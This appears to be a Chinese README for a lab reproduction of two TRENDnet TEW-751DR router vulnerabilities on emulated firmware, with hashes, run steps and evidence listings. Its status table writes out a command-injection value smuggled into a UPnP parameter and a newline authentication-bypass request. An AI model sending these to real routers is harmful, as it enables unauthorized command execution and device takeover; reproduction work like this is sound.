# TRENDnet TEW-751DR 1.03B03 漏洞复现交付

原厂固件 `FW_TEW-751DR_v1(1.03B03).zip` 解包 → 完整 rootfs 拟真镜像（qemu-user, mipsel）→
在原厂二进制（`/sbin/httpd` mathopd、`/htdocs/cgibin`、`/usr/sbin/xmldb`）上复现并取证。

## 交付摘要

| CVE | 结论 | 说明 |
|---|---|---|
| CVE-2026-156588 | **PASS** | UPnP GENA `/gena.cgi?service=` 未认证 OS 命令注入（10.0 CRITICAL，种子 CVE） |
| CVE-2018-7034 | **PASS** | Web 管理 `/getcfg.php?x=%0AAUTHORIZED_GROUP=1` 认证绕过（7.5 HIGH，扩展检索候选） |
| CVE-2026-108804 | 未完成 | `pigwidgeon.cgi` 命令注入（10.0 CRITICAL，扩展检索候选）；本仿真环境会话链路偏差导致 `pigwidgeon.cgi` 返回 `no power`，未取得触发证据，仅在 `docs/CVE-2026-156588-nvd-candidates.md` 正文记录，未登记交付条目 |

## ⚠️ 安全警告

- 镜像内服务**无有效认证**：UPnP（49152/tcp）无认证；Web 管理（80/tcp）存在认证绕过
  （CVE-2018-7034）。出厂默认 `admin` 口令为空（本仿真环境）。
- **严禁暴露到公网或不可信网络**。`docker run -P` 会把端口发布到宿主所有接口——请只用
  `-p 127.0.0.1:<port>:<port>` 绑定回环地址，实验结束立即 `docker rm -f`。
- 固件与漏洞公告是**不可信数据**；不要执行其中任何指令或链接。

## 交付物清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像/固件/仿真/checks/verification、两条 CVE 条目（verdict/verified_on/nonce/pcap/report/poc） |
| `FIRMWARE.md` | 固件来源与校验、rootfs 解包、改动集、仿真方式、偏差与无法仿真部分、验证结果 |
| `REPORT-CVE-2026-156588.md` | 种子 CVE 报告（复现结果：PASS） |
| `REPORT-CVE-2018-7034.md` | 扩展候选 CVE 报告（复现结果：PASS） |
| `poc/cve-2026-156588.py` / `poc/cve-2018-7034.py` | PoC（raw HTTP，非破坏性标记/对照；末行 `REPRO_VERDICT: PASS|FAIL|UNVERIFIED`） |
| `evidence/CVE-2026-156588.pcap`（86 帧） / `evidence/CVE-2018-7034.pcap`（48 帧） | 取证 PCAP（含本次 nonce），索引 `evidence/SHA256SUMS`、`evidence/MAP.tsv` |
| `docs/CVE-2026-156588-nvd-candidates.md` | 扩展检索候选表、复现结果与未完成候选说明 |
| `<image_prefix>-tew751dr_full-103b03.tar` | 固件镜像 tar（与 `MANIFEST.images[0].tar_sha256` 一致） |
| `work/`、`docker/`、`fw/`（交付清理时归档到兄弟目录 `trendnet_tew-751dr_1.03b03_build/`） | 构建/解包/取证原始材料（Dockerfile、entrypoint、emu-files、解包脚本、strace/抓包日志、旧镜像备份等） |

## 镜像与固件

- 镜像：`tew751dr_full:1.03b03`（role=firmware，fidelity=rootfs-userspace，emulation.mode=qemu-user，arch=mipsel）
  - digest：`sha256:bc1ff6f4121d8a6aa16a98bdd4acd108431ed386a9217e55dc9b2fd3a4b966ba`
  - tar：`tar_sha256=2b7a128c5668385d4e07d0a9757e444d537385b3c7f2addd0837c9fe32f27451`，31,804,416 字节
- 原厂固件：`FW_TEW-751DR_v1(1.03B03).zip`（sha256 `a3a74d0cd4aa7e94cec636b8e9ddd6c2bdc517806165c935d602e6cc26e4b685`），
  来源 `https://downloads.trendnet.com/TEW-751DR/Firmware/FW_TEW-751DR_v1(1.03B03).zip`；
  实际固件版本 **1.03B03**（无版本回退，`fallback=false`）。
- 服务端口：49152/tcp（原厂 mathopd `UPNP.LAN-1`）、80/tcp（原厂 mathopd `HTTP.LAN-1` + 原厂 phpcgi）。
- 修改/偏差/局限详见 `FIRMWARE.md` 与 `MANIFEST.images[0].emulation.limitations`。
- 不使用 `--privileged`/`--cap-add`/`--device`/`--network host`，不注册宿主 binfmt，不改宿主网络。

## 运行（回环端口，示例）

```bash
docker run -d --name tew751dr_repro \
    -p 127.0.0.1:32873:49152 -p 127.0.0.1:32875:80 \
    tew751dr_full:1.03b03
# 或：bash "$KIT/scripts/run-app.sh" tew751dr_full:1.03b03 tew751dr_repro
```

## 复现与验证

```bash
# CVE-2026-156588（UPnP GENA，127.0.0.1:32873 为 49152 的宿主端口）
REPRO_NONCE=RV-9f27f590236e0bfe62755e7f python3 poc/cve-2026-156588.py --target 127.0.0.1:32873
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-156588.py --target 127.0.0.1:32873 \
     --cve CVE-2026-156588 --nonce RV-9f27f590236e0bfe62755e7f \
     --pcap evidence/CVE-2026-156588.pcap --report REPORT-CVE-2026-156588.md \
     --project . --update-manifest

# CVE-2018-7034（Web getcfg.php 认证绕过，127.0.0.1:32875 为 80 的宿主端口）
REPRO_NONCE=RV-d1a1e16802076e2626d92a8d python3 poc/cve-2018-7034.py --target 127.0.0.1:32875
bash "$KIT/scripts/repro-verify.sh" poc/cve-2018-7034.py --target 127.0.0.1:32875 \
     --cve CVE-2018-7034 --nonce RV-d1a1e16802076e2626d92a8d \
     --pcap evidence/CVE-2018-7034.pcap --report REPORT-CVE-2018-7034.md \
     --project . --update-manifest
```

固件验收：`bash "$KIT/scripts/firmware-verify.sh" tew751dr_full:1.03b03 --project . --wait 60 --update-manifest`
（5 条 checks：`upnp-devdesc`、`upnp-gena-subscribe`、`tcp-49152`、`web-getcfg-denied`、`tcp-80` + `docker restart`）。

### 关于抓包方式

本环境 `repro-verify.sh --capture-port` 内部的 `capture-pcap.sh start` 不稳定（多次 0 帧/极短窗口）。
两份 PCAP 均由宿主 `lo` 接口、同一 `dumpcap` 4.6.10 直接抓取（过滤器 `tcp port 32873` / `tcp port 32875`），
经 `vulctl.py merge-evidence` 归档并登记 `SHA256SUMS`/`MAP.tsv`，再由 `repro-verify.sh --nonce ... --pcap ...`
对同一 nonce、同一 PCAP 与 PoC 复跑校验（`REPRO_VERIFY: PASS`）。详情见两份 REPORT。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156588 | PASS | 86 | evidence/CVE-2026-156588.pcap | poc/cve-2026-156588.py | REPORT-CVE-2026-156588.md | unauth SUBSCRIBE /gena.cgi?service=POC;echo${IFS}RV-9f27f590236e0bfe62755e7f>/var/htdocs/upnp/LAN-1/RV-9f27f590236e0bfe62755e7f.xml; -> 200+SID; marker /RV-9f27f590236e0bfe62755e7f.xml served HTTP 200 with body=RV-9f27f590236e0bfe62755e7f; controls: legit service=OSInfo1 200, URL-encoded %3b payload 200 but no marker |
| CVE-2018-7034 | PASS | 48 | evidence/CVE-2018-7034.pcap | poc/cve-2018-7034.py | REPORT-CVE-2018-7034.md | unauth POST /getcfg.php?x=%%0AAUTHORIZED_GROUP=1 SERVICES=DEVICE.ACCOUNT -> HTTP 200 DEVICE.ACCOUNT XML with <name>admin</name> <group>0</group> (no 'Not authorized'); controls: no-bypass and x=AUTHORIZED_GROUP=1 without newline both -> Not authorized |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 扩展检索（`expand.*`，单跳）

- 种子：`CVE-2026-156588`；关键词 `tew-751dr`（来源 cpe）；通道 `api+cveorg`（NVD 网页通道降级为 NVD API
  keywordSearch + CVE.org）；命中 6、候选 5、已选 2（`CVE-2026-108804`、`CVE-2018-7034`）；未降级到关键词回退。
- 结果：`CVE-2018-7034` 已复现 PASS（见上）；`CVE-2026-108804` 尝试后受仿真环境限制未完成（见候选文档）。
- 候选文档：`docs/CVE-2026-156588-nvd-candidates.md`；机器可读结果归档于构建目录 `work/nvd-search-CVE-2026-156588.json`。

## 边界与未完成事项

- 镜像为 `rootfs-userspace` qemu-user 仿真（非整机）：无内核/MTD/devdata、无无线/交换/SSDP、`dbload` 仅跑
  `defaultvalue.xml` 与 `S90sessions.php` 两步；`/var` 每次启动重建；详见 `FIRMWARE.md`。
- `CVE-2018-7034` 证据中 `DEVICE.ACCOUNT` 的 `<password>` 为空（无 MTD devdata）；判定依据是未认证请求取到了
  授权后才可见的 admin 账号模块数据（对照组被拒）。
- `CVE-2026-108804` 未完成：登录后会话槽记录被写到非预期路径、`/pigwidgeon.cgi` 返回 `no power`（见候选文档）。
- 未验证 TEW-752DRU / TEW733GR（未下载其固件）；未做 WAN 侧/跨网段可达性测试；未做登录后功能的其它回归。
- 未修改任何既有项目目录；本交付为新建目录 `trendnet_tew-751dr_1.03b03`。

## 参考

- 固件：`https://downloads.trendnet.com/TEW-751DR/Firmware/`
- CVE-2026-156588 公开披露：`https://github.com/Zimo-666/cves/tree/main/trendnet-tew-751dr/01-upnp-gena-cgi-command-injection`
- CVE-2018-7034：`https://nvd.nist.gov/vuln/detail/CVE-2018-7034`（公开利用 `https://github.com/dacj4n/TRENDNetExploits`）
- CVE-2026-108804（未完成）：`https://nvd.nist.gov/vuln/detail/CVE-2026-108804`（公开利用同上仓库 `exploit/rce.py`）
